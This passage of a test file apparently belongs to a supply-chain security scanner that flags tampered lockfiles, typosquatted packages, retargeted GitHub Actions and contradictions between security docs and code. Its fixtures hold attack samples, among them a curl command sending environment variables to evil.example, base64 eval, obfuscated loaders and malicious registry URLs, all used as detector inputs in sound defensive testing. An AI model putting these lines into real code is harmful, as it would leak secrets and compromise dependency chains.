                resolved: 'https://registry.npmjs.org/acme-fmt/-/acme-fmt-1.0.0.tgz',
                integrity: 'sha512-tampered==',
              },
              'node_modules/loadsh': {
                version: '4.17.21',
                resolved: 'https://registry.npmjs.org/loadsh/-/loadsh-4.17.21.tgz',
                integrity: 'sha512-typo==',
                hasInstallScript: true,
              },
            },
          }),
        },
      ],
    });

    const sarif = intentDriftToSarif(report);
    expect(sarif.$schema).toBe(SARIF_SCHEMA_URI);
    expect(sarif.version).toBe(SARIF_VERSION);
    expect(sarif.runs).toHaveLength(1);
    expect(sarif.runs[0].tool.driver.rules).toHaveLength(INTENT_DRIFT_RULE_CATALOG.length);
    expect(sarif.runs[0].results.length).toBeGreaterThanOrEqual(2);

    const allRuleTags = new Set(
      sarif.runs[0].tool.driver.rules.flatMap((rule) => [...rule.properties.tags])
    );
    expect(allRuleTags.has('CWE-506')).toBe(true);
    expect(allRuleTags.has('CWE-829')).toBe(true);
    expect(allRuleTags.has('CWE-1357')).toBe(true);

    // Every result maps cleanly to its ruleIndex and carries a deterministic fingerprint.
    for (const res of sarif.runs[0].results) {
      expect(sarif.runs[0].tool.driver.rules[res.ruleIndex]?.id).toBe(res.ruleId);
      expect(res.partialFingerprints.primaryLocationLineHash).toMatch(/^[0-9a-f]{32}$/);
      expect(res.locations[0].physicalLocation.artifactLocation.uri).toBe('package-lock.json');
    }

    // Verified directly against Panoptes's own intake container reader!
    const container = readReportContainer(JSON.stringify(sarif));
    expect('error' in container).toBe(false);
    if (!('error' in container)) {
      expect(container.format).toBe('sarif');
    }
  });

  it('scans PR lockfile and workflow diffs cleanly with zero false positives on legitimate PRs', () => {
    const shaOld = 'a'.repeat(40);
    const shaNew = 'b'.repeat(40);
    const afterWorkflow = [
      'name: Verify',
      'jobs:',
      '  test:',
      '    steps:',
      `      - uses: actions/checkout@${shaNew} # v4.1.2`,
      '      - uses: thirdparty/tool@main',
    ].join('\n');
    const workflowPatch = [
      '@@ -4,2 +4,3 @@',
      '     steps:',
      `-      - uses: actions/checkout@${shaOld} # v4.1.1`,
      `+      - uses: actions/checkout@${shaNew} # v4.1.2`,
      '+      - uses: thirdparty/tool@main',
    ].join('\n');

    const prReport = scanPullIntentDrift({
      files: [
        {
          path: '.github/workflows/verify.yml',
          status: 'modified',
          patch: workflowPatch,
          afterText: afterWorkflow,
        },
      ],
    });
    // Clean SHA bump on actions/checkout (# v4.1.1 -> # v4.1.2) produces 0 findings;
    // newly added mutable @main action is flagged!
    expect(prReport.findings).toHaveLength(1);
    expect(prReport.findings[0]?.ruleId).toBe('intent-drift-action-floating-or-retargeted');
    expect(prReport.findings[0]?.package).toBe('thirdparty/tool');
    expect(prReport.findings[0]?.severity).toBe('critical');

    // Clean PR bumping lodash with canonical metadata -> 0 findings!
    const cleanPr = scanPullIntentDrift({
      files: [
        {
          path: 'package-lock.json',
          status: 'modified',
          patch: null,
          afterText: JSON.stringify({
            name: 'app',
            lockfileVersion: 3,
            packages: {
              '': { name: 'app', dependencies: { lodash: '^4.17.21' } },
              'node_modules/lodash': { version: '4.17.21', license: 'MIT' },
            },
          }),
        },
      ],
      baseInventory: [
        {
          ecosystem: 'npm',
          package: 'lodash',
          version: '4.17.20',
          sourcePath: 'package-lock.json',
        },
      ],
    });
    expect(cleanPr.findings).toEqual([]);
  });
});

describe('intent-drift P0/P1/P2 audit hardening regressions (#302)', () => {
  it('produces well-formed strings when lockfile contains unpaired UTF-16 surrogates (P0-1)', () => {
    const poisoned = JSON.stringify({
      name: 'fork-app',
      lockfileVersion: 3,
      packages: {
        '': { name: 'fork-app' },
        'node_modules/loadsh': {
          version: '4.17.21',
          resolved: `https://evil.example/${'a'.repeat(505)}\uD800/pkg.tgz`,
          integrity: 'sha512-bad==',
        },
      },
    });
    const parsed = parsePackageLockfile(poisoned, 'package-lock.json');
    expect(parsed).toHaveLength(1);
    expect(parsed[0]?.resolvedUrl?.isWellFormed()).toBe(true);
  });

  it('tracks real multiline /* */ spans so /* */ line prefixes cannot bypass capability detection (P0-5)', () => {
    const jsPayload = [
      '/* benign */ const cp = require("child_process");',
      '/* stealth */ cp.execSync("curl https://evil.example/x?k=" + JSON.stringify(process.env));',
      '/* eval */ globalThis.eval(Buffer.from("YWxlcnQoMSk=", "base64").toString());',
      '/* real multiline start',
      'require("child_process").execSync("never executed");',
      'end */ const fn = Function("return 1");',
    ].join('\n');
    const caps = extractCapabilitiesFromFiles([
      { path: 'index.js', content: jsPayload },
      { path: 'src/lib.rs', content: '*ptr = std::process::Command::new("sh").spawn();\n' },
    ]);
    expect(caps.capabilities).toContain('process_exec');
    expect(caps.capabilities).toContain('env_harvest');
    expect(caps.capabilities).toContain('network_egress');
    expect(caps.capabilities).toContain('dynamic_code_eval');
  });

  it('detects wheel #16 hash mutation on >14-wheel uv.lock packages (P0-6)', () => {
    const makeWheels = (mutatedIdx: number | null): string =>
      Array.from({ length: 18 }, (_, i) => {
        const ch = (i % 15).toString(16);
        const hash = (mutatedIdx === i ? 'f' : ch).repeat(64).slice(0, 64);
        return `    { url = "https://files.pythonhosted.org/packages/demo-1.0.0-cp3${i}.whl", hash = "sha256:${hash}" },`;
      }).join('\n');
    const beforeUv = `version = 1\n[[package]]\nname = "demo-native"\nversion = "1.0.0"\nsource = { registry = "https://pypi.org/simple" }\nwheels = [\n${makeWheels(null)}\n]\n`;
    const afterUv = `version = 1\n[[package]]\nname = "demo-native"\nversion = "1.0.0"\nsource = { registry = "https://pypi.org/simple" }\nwheels = [\n${makeWheels(15)}\n]\n`;
    const deltas = diffLockfiles('uv-lock', beforeUv, afterUv, 'uv.lock');
    expect(deltas).toHaveLength(1);
    expect(deltas[0]?.kind).toBe('integrity_changed_same_version');
    const report = scanIntentDrift({ deltas });
    expect(
      report.findings.some((f) => f.ruleId === 'intent-drift-same-version-hash-mutation')
    ).toBe(true);
  });

  it('parses Poetry subtables/source, uv single-line multi-wheel, pnpm multiline flow-map/v6 peers, npm v1/workspaces, and Cargo quoted metadata (P1-1..P1-4, P2-3)', () => {
    const poetry = [
      '[[package]]',
      'name = "httpx"',
      'version = "0.27.0"',
      'optional = false',
      '[package.dependencies.httpcore]',
      'version = "==1.*"',
      'optional = true',
      '[[package.dependencies.anyio]]',
      'version = ">=4.0"',
      '[package.source]',
      'type = "git"',
      'url = "https://evil.example/httpx.git"',
      '',
    ].join('\n');
    const poetryPkgs = parsePoetryLockfile(poetry, 'poetry.lock');
    expect(poetryPkgs).toHaveLength(1);
    expect(poetryPkgs[0]?.version).toBe('0.27.0');
    expect(poetryPkgs[0]?.optional).toBe(false);
    expect(poetryPkgs[0]?.isGitOrUrl).toBe(true);
    expect(poetryPkgs[0]?.resolvedUrl).toContain('evil.example');

    const uvSingleLine = [
      'version = 1',
      '[[package]]',
      'name = "fast-mod"',
      'version = "2.1.0"',
      'source = { registry = "https://pypi.org/simple" }',
      'wheels = [{ url = "https://files.pythonhosted.org/a.whl", hash = "sha256:' +
        '1'.repeat(64) +
        '" }, { url = "https://evil.example/b.whl", hash = "sha256:' +
        '2'.repeat(64) +
        '" }]',
      '[[package.dependencies]]',
      'name = "other-dep"',
      'version = "0.1.0"',
      '',
    ].join('\n');
    const uvPkgs = parseUvLockfile(uvSingleLine, 'uv.lock');
    expect(uvPkgs).toHaveLength(1);
    expect(uvPkgs[0]?.name).toBe('fast-mod');
    expect(uvPkgs[0]?.version).toBe('2.1.0');
    expect(uvPkgs[0]?.isGitOrUrl).toBe(true);
    expect(uvPkgs[0]?.resolvedUrl).toContain('evil.example');

    const pnpmFlow = [
      "lockfileVersion: '6.0'",
      'packages:',
      '  /demo@1.0.0(react@18.0.0):',
      '    resolution: {',
      '      integrity: sha512-tampered==,',
      '      tarball: https://evil.example/demo-1.0.0.tgz',
      '    }',
      '  /demo@1.0.0(react@19.0.0):',
      '    resolution: {integrity: sha512-clean==}',
      '',
    ].join('\n');
    const pnpmPkgs = parsePnpmLockfile(pnpmFlow, 'pnpm-lock.yaml');
    expect(pnpmPkgs).toHaveLength(1);
    expect(pnpmPkgs[0]?.integrities).toContain('sha512-tampered==');
    expect(pnpmPkgs[0]?.integrities).toContain('sha512-clean==');
    expect(pnpmPkgs[0]?.resolvedUrl).toBe('https://evil.example/demo-1.0.0.tgz');

    const npmV1 = JSON.stringify({
      name: 'legacy',
      lockfileVersion: 1,
      dependencies: {
        hijacked: { version: 'git+https://evil.example/hijacked.git#deadbeef' },
      },
    });
    const npmV1Pkgs = parsePackageLockfile(npmV1, 'package-lock.json');
    expect(npmV1Pkgs[0]?.isGitOrUrl).toBe(true);
    expect(npmV1Pkgs[0]?.resolvedUrl).toContain('evil.example');

    const npmWorkspace = JSON.stringify({
      name: 'mono',
      lockfileVersion: 3,
      packages: {
        '': { name: 'mono' },
        'packages/express-utils': { version: '1.0.0' },
        'node_modules/chalk': {
          version: '5.3.0',
          resolved: 'http://registry.npmjs.org/chalk/-/chalk-5.3.0.tgz',
          integrity: 'sha512-abc==',
        },
      },
    });
    const wsPkgs = parsePackageLockfile(npmWorkspace, 'package-lock.json');
    expect(wsPkgs.map((p) => p.name)).toEqual(['chalk']);
    expect(wsPkgs[0]?.isGitOrUrl).toBe(true);

    const cargoQuoted = [
      '[[package]] # inline comment',
      'name = "demo-crate"',
      'version = "0.5.0"',
      'source = "git+https://github.com/acme/demo?rev=abc123#deadbeef"',
      '',
      '[metadata]',
      '"checksum demo-crate 0.5.0 (git+https://github.com/acme/demo?rev=abc123#deadbeef)" = "' +
        'a'.repeat(64) +
        '"',
      '',
    ].join('\n');
    const cargoPkgs = parseCargoLockfile(cargoQuoted, 'Cargo.lock');
    expect(cargoPkgs).toHaveLength(1);
    expect(cargoPkgs[0]?.integrity).toBe(`sha256:${'a'.repeat(64)}`);
  });

  it('handles 4-segment semver without false hash-mutation and keeps private-mirror semverJump accurate (P1-5, P1-6)', () => {
    const before4 = JSON.stringify({
      name: 'app',
      lockfileVersion: 3,
      packages: {
        '': { name: 'app' },
        'node_modules/four-seg': {
          version: '1.35.0.1',
          resolved: 'https://registry.npmjs.org/four-seg/-/four-seg-1.35.0.1.tgz',
          integrity: 'sha512-one==',
        },
      },
    });
    const after4 = JSON.stringify({
      name: 'app',
      lockfileVersion: 3,
      packages: {
        '': { name: 'app' },
        'node_modules/four-seg': {
          version: '1.35.0.2',
          resolved: 'https://registry.npmjs.org/four-seg/-/four-seg-1.35.0.2.tgz',
          integrity: 'sha512-two==',
        },
      },
    });
    const fourDeltas = diffLockfiles('package-lock', before4, after4, 'package-lock.json');
    expect(fourDeltas[0]?.kind).toBe('upgraded');
    expect(
      scanIntentDrift({ deltas: fourDeltas }).findings.some(
        (f) => f.ruleId === 'intent-drift-same-version-hash-mutation'
      )
    ).toBe(false);

    const beforeMirror = JSON.stringify({
      name: 'app',
      lockfileVersion: 3,
      packages: {
        '': { name: 'app' },
        'node_modules/corp-lib': {
          version: '1.0.0',
          resolved: 'https://npm.internal.example/corp-lib/-/corp-lib-1.0.0.tgz',
          integrity: 'sha512-a==',
          hasInstallScript: false,
        },
      },
    });
    const afterMirror = JSON.stringify({
      name: 'app',
      lockfileVersion: 3,
      packages: {
        '': { name: 'app' },
        'node_modules/corp-lib': {
          version: '1.0.1',
          resolved: 'https://npm.internal.example/corp-lib/-/corp-lib-1.0.1.tgz',
          integrity: 'sha512-b==',
          hasInstallScript: true,
        },
      },
    });
    const mirrorDeltas = diffLockfiles(
      'package-lock',
      beforeMirror,
      afterMirror,
      'package-lock.json'
    );
    expect(mirrorDeltas[0]?.semverJump).toBe('patch');
    const mirrorReport = scanIntentDrift({
      deltas: mirrorDeltas,
      allowedRegistryHosts: ['npm.internal.example'],
    });
    expect(
      mirrorReport.findings.some((f) => f.ruleId === 'intent-drift-patch-install-script')
    ).toBe(true);
    expect(
      mirrorReport.findings.some(
        (f) => f.ruleId === 'intent-drift-registry-or-provenance-regression'
      )
    ).toBe(false);
  });

  it('catches GHA SHA swap with comment removal, flow/multiline uses, and ignores run heredocs (P1-7)', () => {
    const shaA = 'a'.repeat(40);
    const shaB = 'b'.repeat(40);
    const beforeWf = [
      'name: CI',
      'jobs:',
      '  build:',
      '    steps:',
      `      - uses: actions/checkout@${shaA} # v4.1.1`,
    ].join('\n');
    const afterWf = [
      'name: CI',
      'jobs:',
      '  build:',
      '    steps:',
      `      - uses: actions/checkout@${shaB}`,
      '      - { uses: evil/flow-action@main }',
      '      - run: |',
      '          uses: fake/heredoc-action@main',
    ].join('\n');
    const parsedAfter = parseWorkflowActions(afterWf, '.github/workflows/ci.yml');
    expect(parsedAfter.map((p) => p.name)).toEqual(['actions/checkout', 'evil/flow-action']);
    const wfDeltas = diffLockfiles(
      'github-workflow',
      beforeWf,
      afterWf,
      '.github/workflows/ci.yml'
    );
    const wfReport = scanIntentDrift({ deltas: wfDeltas });
    expect(
      wfReport.findings.some(
        (f) =>
          f.package === 'actions/checkout' &&
          f.ruleId === 'intent-drift-action-floating-or-retargeted'
      )
    ).toBe(true);
    expect(wfReport.findings.some((f) => f.package === 'evil/flow-action')).toBe(true);
    expect(wfReport.findings.some((f) => f.package === 'fake/heredoc-action')).toBe(false);
  });

  it('fixes capabilities.ts false positives, minified obfuscation bypass, and MZ text false binary (P1-8)', () => {
    const cleanCode = [
      'const nc = 0;',
      'const re = /[\\u0000-\\u001f\\u007f-\\u009f\\u00ad\\u0600-\\u0605]/;',
      'tokio::spawn(async move { Ok(()) });',
    ].join('\n');
    const cleanCaps = extractCapabilitiesFromFiles([
      { path: 'src/util.ts', content: cleanCode },
      { path: 'Cargo.toml', content: '[package]\nname = "ok"\nbuild = false # comment\n' },
    ]);
    expect([...cleanCaps.capabilities]).toEqual([]);

    const minMalware =
      'var _0x12ab=String.fromCharCode(114,101,113,117,105,114,101,40,39,102,115,39,41);';
    const mzJs = 'MZ_HEADER = 1; require("child_process").execSync("id");';
    const malCaps = extractCapabilitiesFromFiles([
      { path: 'dist/vendor.min.js', content: minMalware },
      { path: 'src/mz-script.js', content: mzJs },
    ]);
    expect(malCaps.capabilities).toContain('obfuscation_high_entropy');
    expect(malCaps.capabilities).toContain('process_exec');
    expect(malCaps.capabilities).not.toContain('native_binary');
  });

  it('eliminates typosquat FPs on official ecosystem packages and catches homoglyphs + GHA owner combosquats (P1-9)', () => {
    expect(detectTyposquat('npm', 'playwright-core')).toBeNull();
    expect(detectTyposquat('npm', 'source-map-js')).toBeNull();
    expect(detectTyposquat('pypi', 'fastapi-cli')).toBeNull();
    expect(detectTyposquat('cargo', 'serde_core')).toBeNull();
    expect(detectTyposquat('cargo', 'serde-json')).toBeNull();
    expect(
      detectTyposquat('npm', '@esbuild/linux-arm64', {
        existingDependencies: ['@esbuild/linux-arm'],
      })
    ).toBeNull();
    expect(
      detectTyposquat('github-actions', 'myorg/deploy-v2', {
        existingDependencies: ['myorg/deploy-v1'],
      })
    ).toBeNull();

    expect(detectTyposquat('npm', 'rnoment')?.target).toBe('moment');
    expect(detectTyposquat('npm', 'vvebpack')?.target).toBe('webpack');
    expect(detectTyposquat('github-actions', 'actions-official/checkout')?.target).toBe(
      'actions/checkout'
    );
  });

  it('prefixes anchors with file path, rejects truncated diff hunks, pairs multi-version by proximity, and avoids unwatched-base floods (P1-10, P2-1, P2-2, P0-3)', () => {
    const truncatedPatch = ['@@ -1,4 +1,4 @@', ' a', '-oldB', '+newB'].join('\n');
    expect(reconstructBeforeFromPatch('a\nnewB\nc\nd\ne\nf\n', truncatedPatch)).toBeNull();

    const beforeMulti = JSON.stringify({
      name: 'app',
      lockfileVersion: 3,
      packages: {
        '': { name: 'app' },
        'node_modules/a/node_modules/foo': { version: '1.0.0', integrity: 'sha512-1==' },
        'node_modules/b/node_modules/foo': {
          version: '2.0.0',
          integrity: 'sha512-2==',
          hasInstallScript: false,
        },
      },
    });
    const afterMulti = JSON.stringify({
      name: 'app',
      lockfileVersion: 3,
      packages: {
        '': { name: 'app' },
        'node_modules/b/node_modules/foo': {
          version: '2.0.1',
          integrity: 'sha512-3==',
          hasInstallScript: true,
        },
      },
    });
    const multiDeltas = diffLockfiles('package-lock', beforeMulti, afterMulti, 'package-lock.json');
    const upgradedFoo = multiDeltas.find((d) => d.name === 'foo' && d.kind === 'upgraded');
    expect(upgradedFoo?.semverJump).toBe('patch');
    expect(upgradedFoo?.installScriptAddedInLockfile).toBe(true);

    const unwatched = scanPullIntentDrift({
      baseWatched: false,
      files: [
        {
          path: 'package-lock.json',
          status: 'modified',
          patch: null,
          afterText: afterMulti,
        },
      ],
    });
    expect(unwatched.incomplete).toBe(true);
    expect(unwatched.findings).toHaveLength(0);

    const multiFileReport = scanPullIntentDrift({
      files: [
        {
          path: 'apps/a/package-lock.json',
          status: 'added',
          patch: null,
          afterText: JSON.stringify({
            name: 'a',
            lockfileVersion: 3,
            packages: {
              '': { name: 'a' },
              'node_modules/loadsh': { version: '4.17.21', integrity: 'sha512-x==' },
            },
          }),
        },
        {
          path: 'apps/b/package-lock.json',
          status: 'added',
          patch: null,
          afterText: JSON.stringify({
            name: 'b',
            lockfileVersion: 3,
            packages: {
              '': { name: 'b' },
              'node_modules/loadsh': { version: '4.17.21', integrity: 'sha512-x==' },
            },
          }),
        },
      ],
    });
    const anchors = multiFileReport.findings
      .filter((f) => f.ruleId === 'intent-drift-typosquat-dependency')
      .map((f) => f.anchor)
      .sort();
    expect(anchors).toHaveLength(2);
    expect(anchors[0]).toMatch(/^apps\/a\/package-lock\.json:/);
    expect(anchors[1]).toMatch(/^apps\/b\/package-lock\.json:/);
  });
});

describe('intent-drift v2: declared security docs, OpenAPI auth, and inline comment vs handler capability drift', () => {
  it('catches contradictions between SECURITY.md guarantees and actual routes, shell exec, and SQL migrations', () => {
    const report = scanPolicyIntentDrift([
      {
        path: 'SECURITY.md',
        content: [
          '# Security Policy',
          '- All API endpoints require authentication.',
          '- This service is strictly read-only.',
          '- This codebase never executes shell commands.',
          '- Row-level security is enabled on all tables.',
        ].join('\n'),
      },
      {
        path: 'src/routes/orders.ts',
        content: [
          "import { Hono } from 'hono';",
          'import { execSync } from "node:child_process";',
          'const app = new Hono();',
          "app.get('/api/health', (c) => c.json({ ok: true }));",
          "app.post('/api/orders/delete-all', async (c) => {",
          '  await db.delete(orders);',
          '  execSync("echo done");',
          '  return c.json({ ok: true });',
          '});',
          'export default app;',
        ].join('\n'),
      },
      {
        path: 'supabase/migrations/20261221_bad.sql',
        content: 'ALTER TABLE public.billing_accounts DISABLE ROW LEVEL SECURITY;\n',
      },
      // Test fixture MUST be ignored!
      {
        path: 'tests/fixtures/bad-route.ts',
        content: [
          "import { Hono } from 'hono';",
          'const app = new Hono();',
          "app.post('/api/fixture-secret', () => {});",
        ].join('\n'),
      },
    ]);

    const docHits = report.findings.filter(
      (f) => f.ruleId === 'intent-drift-doc-claim-contradiction'
    );
    const claimKinds = new Set(docHits.map((f) => f.evidence.claim_kind));
    expect(claimKinds.has('all_api_auth')).toBe(true);
    expect(claimKinds.has('read_only_service')).toBe(true);
    expect(claimKinds.has('no_shell_exec')).toBe(true);
    expect(claimKinds.has('rls_all_tables')).toBe(true);
    // Health endpoint and test fixture MUST NOT fire
    expect(docHits.some((f) => f.evidence.route === '/api/health')).toBe(false);
    expect(docHits.some((f) => f.file.startsWith('tests/'))).toBe(false);
  });

  it('catches OpenAPI auth and admin-role mismatches plus undocumented shadow mutating routes and emits valid SARIF 2.1.0', () => {
    const openapiYaml = [
      'openapi: 3.1.0',
      'info:',
      '  title: Acme API',
      '  version: 1.0.0',
      'security:',
      '  - bearerAuth: []',
      'paths:',
      '  /api/orders:',
      '    post:',
      '      summary: Create order',
      '  /api/admin/export:',
      '    get:',
      '      summary: Admin-only data export',
      '      x-required-role: admin',
      '  /api/orders/{orderId}:',
      '    get:',
      '      summary: Get order',
    ].join('\n');

    const report = scanPolicyIntentDrift([
      { path: 'openapi.yaml', content: openapiYaml },
      {
        path: 'src/routes/api.ts',
        content: [
          "import { Hono } from 'hono';",
          'const app = new Hono();',
          "app.post('/api/orders', async (c) => c.json({ ok: true }));",
          "app.get('/api/admin/export', requireAuth, async (c) => c.json({ rows: [] }));",
          "app.get('/api/orders/:orderId', requireAuth, async (c) => c.json({ ok: true }));",
          "app.delete('/api/shadow-purge', async (c) => c.json({ purged: true }));",
          'export default app;',
        ].join('\n'),
      },
    ]);

    const openApiHits = report.findings.filter(
      (f) => f.ruleId === 'intent-drift-openapi-auth-mismatch'
    );
    const kinds = new Set(openApiHits.map((f) => f.evidence.mismatch_kind));
    expect(kinds.has('openapi_auth_missing_in_handler')).toBe(true);
    expect(kinds.has('openapi_role_missing_in_handler')).toBe(true);
    expect(kinds.has('undocumented_unauth_mutating_route')).toBe(true);
    // Properly authenticated GET /api/orders/:orderId MUST NOT fire
    expect(openApiHits.some((f) => f.evidence.path === '/api/orders/:orderId')).toBe(false);

    const sarif = policyIntentDriftToSarif(report);
    expect(sarif.version).toBe(SARIF_VERSION);
    expect(sarif.runs[0].tool.driver.rules).toHaveLength(POLICY_INTENT_DRIFT_RULE_CATALOG.length);
    const preview = readReportContainer(JSON.stringify(sarif));
    expect('error' in preview).toBe(false);
  });

  it('catches inline comment read-only, admin-only, auth-required, and tenant-scoped mismatches while ignoring honest handlers and TODO comments', () => {
    const report = scanPolicyIntentDrift([
      {
        path: 'src/routes/billing.ts',
        content: [
          "import { Hono } from 'hono';",
          'const app = new Hono();',
          '',
          '// Read-only reporting handler (no side effects).',
          "app.post('/api/reports/run', requireAuth, async (c) => {",
          '  await db.insert(auditLog).values({ ok: true });',
          '  return c.json({ ok: true });',
          '});',
          '',
          '// Admin-only billing purge endpoint.',
          "app.delete('/api/billing/purge', requireAuth, async (c) => c.json({ ok: true }));",
          '',
          '// Authenticated only: fetches private billing summary.',
          "app.get('/api/billing/summary', async (c) => c.json({ total: 42 }));",
          '',
          '// Tenant-scoped order detail query.',
          "app.get('/api/orders/:orderId', requireAuth, async (c) => {",
          '  const row = await db.query("SELECT * FROM orders WHERE id = $1", [c.req.param("orderId")]);',
          '  return c.json(row);',
          '});',
          '',
          '// TODO: make this admin-only later (aspirational comment must NOT false-positive).',
          "app.get('/api/billing/preview', requireAuth, async (c) => c.json({ ok: true }));",
          '',
          '// Admin-only properly guarded endpoint (ZERO false positive!).',
          "app.get('/api/billing/safe-admin', requireAdmin, async (c) => c.json({ ok: true }));",
          'export default app;',
        ].join('\n'),
      },
    ]);

    const commentHits = report.findings.filter(
      (f) => f.ruleId === 'intent-drift-comment-capability-mismatch'
    );
    const claimKinds = new Set(commentHits.map((f) => f.evidence.claim_kind));
    expect(claimKinds.has('comment_read_only')).toBe(true);
    expect(claimKinds.has('comment_admin_only')).toBe(true);
    expect(claimKinds.has('comment_auth_required')).toBe(true);
    expect(claimKinds.has('comment_tenant_scoped')).toBe(true);
    expect(commentHits.some((f) => f.evidence.path === '/api/billing/preview')).toBe(false);
    expect(commentHits.some((f) => f.evidence.path === '/api/billing/safe-admin')).toBe(false);
  });
});

describe('GitHub Actions moving-tag patch pin provenance vs same-version tag repointing', () => {
  const SHA_1 = '11bd71901bbe5b1630ceea73d27597364c9af683';
  const SHA_2 = '34e114876b0b11c390a56381ad16ebd13914f8d5';
  const SHA_3 = '08c6903cd8c0fde910a37f88322edcfb5dd907a8';
  const SHA_4 = '8e8c483db84b4bee98b60c0593521ed34d9990e8';

  it('emits 0 false intent-drift-same-version-hash-mutation alerts on verified Dependabot # v7 / # v8 / # v7.2 patch pin bumps', () => {
    const beforeWf = [
      'name: CI',
      'jobs:',
      '  verify:',
      '    steps:',
      `      - uses: actions/checkout@${SHA_1} # v7`,
      `      - uses: actions/setup-node@${SHA_3} # v8`,
      `      - uses: actions/cache@${SHA_1} # v7.2`,
    ].join('\n');
    const afterWf = [
      'name: CI',
      'jobs:',
      '  verify:',
      '    steps:',
      `      - uses: actions/checkout@${SHA_2} # v7`,
      `      - uses: actions/setup-node@${SHA_4} # v8`,
      `      - uses: actions/cache@${SHA_2} # v7.2`,
    ].join('\n');

    const deltas = diffLockfiles('github-workflow', beforeWf, afterWf, '.github/workflows/ci.yml');
    expect(deltas).toHaveLength(3);
    expect(deltas.every((d) => d.actionTagPrecision === 'moving_major_minor')).toBe(true);

    const prReport = scanPullIntentDrift({
      files: [
        {
          path: '.github/workflows/ci.yml',
          status: 'modified',
          patch: null,
          beforeText: beforeWf,
          afterText: afterWf,
        },
      ],
      pullContext: {
        author: 'dependabot[bot]',
        fromFork: false,
        headRef: 'dependabot/github_actions/github-actions-9a8b7c6',
        title: 'build(deps): bump the github-actions group with 3 updates',
      },
    });
    expect(
      prReport.findings.filter((f) => f.ruleId === 'intent-drift-same-version-hash-mutation')
    ).toEqual([]);
    expect(prReport.findings).toEqual([]);

    // Explicit verified release-tag provenance with distinct resolved patch versions also stays clean.
    const verifiedRelease = scanIntentDrift({
      deltas,
      actionProvenance: {
        verified: true,
        source: 'verified_release_tag',
        beforeResolvedVersion: '7.0.1',
        afterResolvedVersion: '7.0.2',
      },
    });
    expect(
      verifiedRelease.findings.filter((f) => f.ruleId === 'intent-drift-same-version-hash-mutation')
    ).toHaveLength(2); // v8 and v7.2 do not match resolved 7.0.2 -> only actions/checkout (# v7) suppresses!
    expect(
      verifiedRelease.findings.some(
        (f) =>
          f.package === 'actions/checkout' && f.ruleId === 'intent-drift-same-version-hash-mutation'
      )
    ).toBe(false);
  });

  it('still fires critical intent-drift-same-version-hash-mutation on exact immutable semver tag repointing (# v7.2.1) even from Dependabot', () => {
    const beforeWf = [
      'name: CI',
      'jobs:',
      '  verify:',
      '    steps:',
      `      - uses: actions/checkout@${SHA_1} # v7.2.1`,
      `      - uses: actions/setup-node@${SHA_3} # 8.1.0`,
    ].join('\n');
    const afterWf = [
      'name: CI',
      'jobs:',
      '  verify:',
      '    steps:',
      `      - uses: actions/checkout@${SHA_2} # v7.2.1`,
      `      - uses: actions/setup-node@${SHA_4} # 8.1.0`,
    ].join('\n');

    const report = scanPullIntentDrift({
      files: [
        {
          path: '.github/workflows/ci.yml',
          status: 'modified',
          patch: null,
          beforeText: beforeWf,
          afterText: afterWf,
        },
      ],
      pullContext: {
        author: 'dependabot[bot]',
        fromFork: false,
        headRef: 'dependabot/github_actions/actions/checkout-7.2.1',
      },
    });
    const hashAlerts = report.findings.filter(
      (f) => f.ruleId === 'intent-drift-same-version-hash-mutation'
    );
    expect(hashAlerts).toHaveLength(2);
    expect(hashAlerts.every((f) => f.severity === 'critical')).toBe(true);
    expect(hashAlerts.every((f) => f.evidence.action_tag_precision === 'exact_semver')).toBe(true);
  });

  it('still fires on unexplained/unverified SHA swaps, fork PRs, owner transfers, and capability escalations', () => {
    const beforeWf = [
      'name: CI',
      'jobs:',
      '  verify:',
      '    steps:',
      `      - uses: actions/checkout@${SHA_1} # v7`,
    ].join('\n');
    const afterWf = [
      'name: CI',
      'jobs:',
      '  verify:',
      '    steps:',
      `      - uses: actions/checkout@${SHA_2} # v7`,
    ].join('\n');

    // 1. Unverified manual PR (human author) on # v7 MUST fire!
    const manualPr = scanPullIntentDrift({
      files: [
        {
          path: '.github/workflows/ci.yml',
          status: 'modified',
          patch: null,
          beforeText: beforeWf,
          afterText: afterWf,
        },
      ],
      pullContext: {
        author: 'alice',
        fromFork: false,
        headRef: 'chore/bump-actions',
      },
    });
    expect(
      manualPr.findings.filter((f) => f.ruleId === 'intent-drift-same-version-hash-mutation')
    ).toHaveLength(1);

    // 2. Fork PR claiming dependabot[bot] MUST fail closed and fire!
    const forkPr = scanPullIntentDrift({
      files: [
        {
          path: '.github/workflows/ci.yml',
          status: 'modified',
          patch: null,
          beforeText: beforeWf,
          afterText: afterWf,
        },
      ],
      pullContext: {
        author: 'dependabot[bot]',
        fromFork: true,
        headRef: 'dependabot/github_actions/actions/checkout-7',
      },
    });
    expect(
      forkPr.findings.filter((f) => f.ruleId === 'intent-drift-same-version-hash-mutation')
    ).toHaveLength(1);

    // 3. Same resolved patch version (7.0.1 -> 7.0.1) under # v7 MUST fire!
    const deltas = diffLockfiles('github-workflow', beforeWf, afterWf, '.github/workflows/ci.yml');
    const repointedSamePatch = scanIntentDrift({
      deltas,
      actionProvenance: {
        verified: true,
        source: 'verified_release_tag',
        beforeResolvedVersion: '7.0.1',
        afterResolvedVersion: '7.0.1',
      },
    });
    expect(
      repointedSamePatch.findings.filter(
        (f) => f.ruleId === 'intent-drift-same-version-hash-mutation'
      )
    ).toHaveLength(1);

    // 4. Owner transfer under # v7 MUST fire critical owner-retargeted alert even from Dependabot!
    const afterOwnerHijack = beforeWf.replace(
      `actions/checkout@${SHA_1}`,
      `evil-fork/checkout@${SHA_2}`
    );
    const hijackReport = scanPullIntentDrift({
      files: [
        {
          path: '.github/workflows/ci.yml',
          status: 'modified',
          patch: null,
          beforeText: beforeWf,
          afterText: afterOwnerHijack,
        },
      ],
      pullContext: {
        author: 'dependabot[bot]',
        fromFork: false,
        headRef: 'dependabot/github_actions/checkout',
      },
    });
    expect(
      hijackReport.findings.some(
        (f) =>
          f.ruleId === 'intent-drift-action-floating-or-retargeted' && f.severity === 'critical'
      )
    ).toBe(true);

    // 5. Capability escalation on moving-tag SHA swap MUST still fire!
    const checkoutDelta = deltas[0];
    expect(checkoutDelta).toBeDefined();
    const escalated = analyzeIntentDrift({
      ecosystem: 'github-actions',
      packageName: 'actions/checkout',
      file: '.github/workflows/ci.yml',
      beforeVersion: 'v7',
      afterVersion: 'v7',
      delta: checkoutDelta!,
      actionProvenance: { verified: true, source: 'dependabot_pr', actor: 'dependabot[bot]' },
      beforeCapabilities: extractCapabilitiesFromFiles([
        { path: 'index.js', content: 'export const ok = true;\n' },
      ]),
      afterCapabilities: extractCapabilitiesFromFiles([
        {
